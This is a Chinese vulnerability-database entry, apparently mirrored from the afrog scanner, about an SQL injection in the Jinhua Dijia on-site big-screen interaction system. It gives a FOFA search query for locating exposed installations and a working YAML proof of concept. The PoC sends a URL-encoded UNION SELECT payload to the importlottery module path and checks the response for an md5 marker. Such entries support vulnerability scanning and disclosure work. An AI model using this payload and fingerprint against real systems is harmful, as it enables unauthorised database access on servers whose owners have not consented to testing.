---
title: 'jinhuadijia-daping-index-sqli: 金华迪加现场大屏互动系统index存在SQL注入漏洞'
cve: ''
severity: 高危
type: ''
vendor: ''
product: 金华迪加现场大屏互动系统
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/jinhuadijia-daping-index-sqli.yaml
biupoc_url: https://poc.biu.life/ti/Xpaal3n4SergqAOwTOSstXlrXcQLZLsjKEkl6ED8Mm8TdLISBiDUloOcceWhcRblaymIa-zCxKT0I7MjigQj_Ui9yjpy9AWPU_QjSKMgRJQZb59JomiL4zVwhGTsLFF192BWjAq_rsASS7ijjbdg0D0uIruV9m2J
references:
- https://ddpoc.com/DVB-2025-9782.html
- https://bdziyi.com/58467/
- https://cn-sec.com/archives/3933087.html
- https://ddpoc.com/DVB-2025-9167.html
- https://bdziyi.com/58465/
- https://www.ddpoc.com/DVB-2025-9019.html
- https://cn-sec.com/archives/4419198.html
- https://ddpoc.com/DVB-2025-9018.html
- https://ddpoc.com/DVB-2025-9783.html
- https://cn-sec.com/archives/3934646.html
- https://ddpoc.com/DVB-2025-9045.html
- https://adg.csdn.net/694cfdbb5b9f5f31781ac04d.html
---

# jinhuadijia-daping-index-sqli: 金华迪加现场大屏互动系统index存在SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Xpaal3n4SergqAOwTOSstXlrXcQLZLsjKEkl6ED8Mm8TdLISBiDUloOcceWhcRblaymIa-zCxKT0I7MjigQj_Ui9yjpy9AWPU_QjSKMgRJQZb59JomiL4zVwhGTsLFF192BWjAq_rsASS7ijjbdg0D0uIruV9m2J) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：金华迪加现场大屏互动系统
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

金华迪加现场大屏互动系统index存在SQL注入fofa: body="/wall/themes/meepo/assets/images/defaultbg.jpg" || title="现场活动大屏幕系统"

## PoC

```yaml
id: jinhuadijia-daping-index-sqli

info:
  name: 金华迪加现场大屏互动系统index存在SQL注入漏洞
  author: AVIC123
  severity: high
  verified: true
  description: |-
    金华迪加现场大屏互动系统index存在SQL注入
    fofa: body="/wall/themes/meepo/assets/images/defaultbg.jpg" || title="现场活动大屏幕系统"
  reference:
    - https://vip.bdziyi.com/58467/
  tags: jinhuadijia,daping,sqli
  created: 2025/08/20

rules:
  r0:
    request:
      method: GET
      path: /Modules/module.php?m=importlottery&c=admin&a=index&txt=%25%22%29%20%75%6e%69%6f%6e%20%73%65%6c%65%63%74%20%31%2c%32%2c%33%2c%6d%64%35%28%31%29%2c%35%23
    expression: response.status == 200 && response.body.bcontains(b'c4ca4238a0b923820dcc509a6f75849b')

expression: r0()
```

独立文件：[`pocs/2025/2025_jinhuadijia-daping-index-sqli-金华迪加现场大屏互动系统index存在sql注入漏洞.yaml`](../../pocs/2025/2025_jinhuadijia-daping-index-sqli-金华迪加现场大屏互动系统index存在sql注入漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/jinhuadijia-daping-index-sqli.yaml
- https://ddpoc.com/DVB-2025-9782.html
- https://bdziyi.com/58467/
- https://cn-sec.com/archives/3933087.html
- https://ddpoc.com/DVB-2025-9167.html
- https://bdziyi.com/58465/
- https://www.ddpoc.com/DVB-2025-9019.html
- https://cn-sec.com/archives/4419198.html
- https://ddpoc.com/DVB-2025-9018.html
- https://ddpoc.com/DVB-2025-9783.html
- https://cn-sec.com/archives/3934646.html
- https://ddpoc.com/DVB-2025-9045.html
- https://adg.csdn.net/694cfdbb5b9f5f31781ac04d.html
